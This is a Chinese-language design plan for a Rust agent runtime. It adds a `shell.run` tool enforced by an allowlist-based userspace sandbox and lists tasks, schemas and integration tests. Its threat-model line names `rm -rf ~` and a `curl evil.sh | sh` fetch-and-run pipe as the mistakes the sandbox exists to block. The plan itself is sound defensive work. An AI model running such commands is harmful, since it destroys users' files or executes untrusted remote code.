# Plan 7 — Sandbox + `shell.run`

**前置 tag**：`v0.6.0-plan-6-complete`。
**目标 tag**：`v0.7.0-plan-7-complete`。

**范围**：spec §7 L0 列了 `shell.run` 作为 v1 builtin，spec §5.3 列了 sandbox 作为 v1 必备。本 plan 合并这两件事——加 `shell.run` builtin，并把它强制套上 SandboxPolicy（argv 白名单 + 工作目录限制 + timeout + 输出截断）。

## v1 务实策略（vs spec §5.3 的完整版）

spec §5.3 原文："v1：Linux 优先；复用 codex-rs 的 `sandboxing` crate（landlock + seccomp + bwrap）"。

但 codex `sandboxing` crate 依赖 8+ 个 codex-internal crate（codex-install-context / codex-process-hardening / codex-protocol / codex-utils-absolute-path / globset 等），整个 vendor 进 codeY 不现实。

折中：

| 防护层 | v1 (本 plan) | v2 |
|---|---|---|
| argv 白名单 | ✓ 强制 | ✓ |
| 工作目录限制 | ✓ 强制 | ✓ |
| 子进程 timeout | ✓ | ✓ |
| 输出大小上限 | ✓ | ✓ |
| env 白名单 | ✓ | ✓ |
| 文件系统隔离 (landlock) | ✗ | ✓ |
| 系统调用过滤 (seccomp) | ✗ | ✓ |
| user namespace (bwrap) | ✗ | ✓ |

v1 的真实威胁模型："让 Claude 不能因为口误执行 `rm -rf ~` 或 `curl evil.sh \| sh`"。argv 白名单足以挡住绝大多数。Kernel-level 隔离对抗的是更强的威胁（恶意 binary 主动越界），那是 v2。

spec §5.3 会同步更新为"v1 走 argv 白名单 + 进程超时；landlock/seccomp/bwrap 进 v2 sandbox 强化"。

---

## 设计要点（先锁）

### 1. `SandboxPolicy`

```rust
#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct SandboxPolicy {
    /// 允许 exec 的程序绝对路径白名单。
    /// 命中策略：argv[0] 必须 == 列表中某个 PathBuf 的字面相等
    /// （不解析 PATH，不做 realpath；调用方负责传 canonical 路径）
    pub allowed_programs: Vec<PathBuf>,

    /// 允许传入的工作目录白名单（与 fs builtins 共享语义）。
    /// command 的 cwd 必须等于其中之一，否则拒绝。
    pub allowed_cwd: Vec<PathBuf>,

    /// 子进程墙钟超时
    pub timeout: Duration,

    /// stdout + stderr 各自的字节上限；超出后被截断并加 "...[truncated]"
    pub max_output_bytes: usize,

    /// 子进程可见的环境变量名称白名单。其他全部 unset
    pub env_allowlist: Vec<String>,
}

impl SandboxPolicy {
    pub fn restrictive_default(cwd: PathBuf) -> Self;  // 1MB cap, 30s timeout
}
```

### 2. `shell.run` builtin

```rust
pub struct ShellRun {
    policy: Arc<SandboxPolicy>,
}

impl ShellRun {
    pub fn new(policy: Arc<SandboxPolicy>) -> Self;
}

#[async_trait]
impl Tool for ShellRun {
    fn name(&self) -> &str { "shell.run" }
    fn version(&self) -> &str { "1.0.0" }
    fn input_schema(&self) -> &JsonValue { ... }
    fn output_schema(&self) -> &JsonValue { ... }
    fn is_pure(&self) -> bool { false }
    fn cache_ttl_secs(&self) -> Option<u64> { None }
    async fn invoke(&self, inputs: &JsonValue) -> Result<JsonValue, ToolError>;
}
```

**input_schema**：
```json
{ "type": "object",
  "properties": {
    "program": { "type": "string" },
    "args":    { "type": "array", "items": { "type": "string" } },
    "cwd":     { "type": "string" }
  },
  "required": ["program", "args", "cwd"]
}
```

**output_schema**：
```json
{ "type": "object",
  "properties": {
    "exit_code":   { "type": "integer" },
    "stdout":      { "type": "string" },
    "stderr":      { "type": "string" },
    "duration_ms": { "type": "integer" },
    "truncated":   { "type": "boolean" }
  },
  "required": ["exit_code", "stdout", "stderr", "duration_ms", "truncated"]
}
```

**invoke 流程**：
1. 解析 program / args / cwd
2. 检查 `program` 是否在 `allowed_programs`（精确字符串相等）
3. 检查 `cwd` 是否在 `allowed_cwd`
4. 构造 `tokio::process::Command`：
   - `.env_clear()` 然后按 allowlist 重新 `.env(name, val)`
   - `.current_dir(cwd)`
   - `.args(args)`
   - `.stdin(Stdio::null())` `.stdout(Stdio::piped())` `.stderr(Stdio::piped())`
5. spawn + 用 `tokio::time::timeout(policy.timeout, child.wait_with_output())` 包裹
6. 超时：kill child，返回 `ToolError::Other("shell.run: timeout after {N}s")`
7. 完成：截断 stdout/stderr 到 `max_output_bytes`，组装 output JSON

**绝不**：
- 不通过 `sh -c`（避免 shell 注入）
- 不解析 PATH（让模型显式给绝对路径）
- 不允许传 env override（env 由 policy 控制）
- 不让模型指定 timeout（policy 控制）

### 3. 注册 helper

新增 `register_builtins_with_shell(registry, allowed_roots, sandbox_policy)`：

```rust
pub fn register_builtins_with_shell(
    registry: &mut ToolRegistry,
    allowed_roots: Arc<Vec<PathBuf>>,
    sandbox_policy: Arc<SandboxPolicy>,
) {
    register_builtins(registry, allowed_roots);
    registry.register(Arc::new(shell_run::ShellRun::new(sandbox_policy)));
}
```

`register_builtins` 不变（不强制注册 shell.run，因为有些场景不想要 shell）。

### 4. 公开 surface

`core/runtime/src/builtins/mod.rs`：
- `pub mod shell_run;`
- 加 `register_builtins_with_shell` 函数

`core/runtime/src/sandbox.rs` (new)：
- `SandboxPolicy` struct
- `restrictive_default`

`core/runtime/src/lib.rs`：
- `pub mod sandbox;`
- re-export `SandboxPolicy`

---

## Task 拆分（5 个）

### Task A — SandboxPolicy + sandbox.rs

**Files**：
- `core/runtime/src/sandbox.rs` (new): SandboxPolicy + restrictive_default + 单元测试覆盖 default 值
- `core/runtime/src/lib.rs`: `pub mod sandbox;` + `pub use sandbox::SandboxPolicy;`

**Commit msg**：`feat(runtime): SandboxPolicy — argv/cwd/env allowlist + timeout + output cap`

### Task B — `shell.run` builtin

**Files**：
- `core/runtime/src/builtins/shell_run.rs` (new): ShellRun struct + Tool impl
- `core/runtime/src/builtins/mod.rs`: `pub mod shell_run;` + `register_builtins_with_shell` helper

**关键实现**：
- 用 `tokio::process::Command`
- timeout 超时后 `child.kill().await.ok()`
- 输出截断：读完后 if len > max → `truncate(max).extend_from_slice(b"...[truncated]")`
- 拒绝（白名单不通过）→ `ToolError::Other("shell.run: program not in allowlist: ...")` 或 `ToolError::PathNotAllowed`

**Commit msg**：`feat(runtime): shell.run builtin — enforced through SandboxPolicy`

### Task C — 集成测试

**Files**：
- `core/runtime/tests/shell_run.rs`：
  1. policy 允许 `/bin/echo`，cwd=`/tmp`；invoke `echo hello` → 期望 stdout=`hello\n` exit=0
  2. policy 不允许 `/bin/echo` (空 allowlist) → 期望 `ToolError`
  3. cwd 不在 allowlist → 期望 `ToolError`
  4. timeout：`/bin/sleep 60`，policy.timeout=200ms → 期望 `ToolError`（含 "timeout"）
  5. output 截断：`yes` 命令跑 100ms（或更精确 — `seq 1 100000`），max_output_bytes=1024 → 期望 `truncated=true` 且 stdout len ≤ 1024+15
  6. env_allowlist：policy 允许 `PATH`；启动前 set `FOO=bar`；用 `env` 程序看输出不含 `FOO=`，含 `PATH=`（如果系统有 PATH）

测试要求绝对路径 `/bin/echo`，`/bin/sleep`，`/usr/bin/yes`，`/usr/bin/env` — 这些在 Linux/WSL2 上常见。测试在 `#[cfg(target_os = "linux")]` gate（避免别的平台跑挂）。

**Commit msg**：`test(runtime): shell.run integration — allowlist, timeout, output cap`

### Task D — Plan + Session 演示集成（可选；本 plan 不写代码，仅文档说明）

不动 code；在 README 给一个完整 example 把 `register_builtins_with_shell` 接进 Session。

### Task E — README + spec + tag

**Files**：
- README：加 Shell + Sandbox 段
- spec §5.3：标 v1 sandbox = argv/cwd/env allowlist + timeout + output cap；landlock/seccomp/bwrap 进 v2
- spec §7 L0 列表：`shell.run` 已落地
- fmt + clippy
- `git tag -a v0.7.0-plan-7-complete -m "..."`

**Commit msg**：`docs: Plan 7 cleanup — README + spec — shell.run + userspace sandbox v1 landed`

---

## 验收清单

- [ ] `cargo test --workspace` 全绿（104 + ~6 = 约 110）
- [ ] `cargo clippy --workspace --all-targets -- -D warnings` 干净
- [ ] `cargo fmt --all -- --check` 干净
- [ ] tag `v0.7.0-plan-7-complete` 存在
- [ ] spec §5.3 + §7 列表反映 v1 实际状态

---

## 已知简化（v2 polish）

- 无 kernel-level 文件系统隔离 (landlock)
- 无系统调用过滤 (seccomp)
- 无 user namespace 隔离 (bwrap)
- 不解析 `$PATH`，调用方需传绝对路径
- 不支持 stdin 输入到 shell.run
- 不支持 detach / background process
- timeout 是墙钟，不是 CPU 时间
- 测试只在 Linux 跑（其他平台 cfg gate 掉）
- env_allowlist 是简单字符串匹配，不支持通配
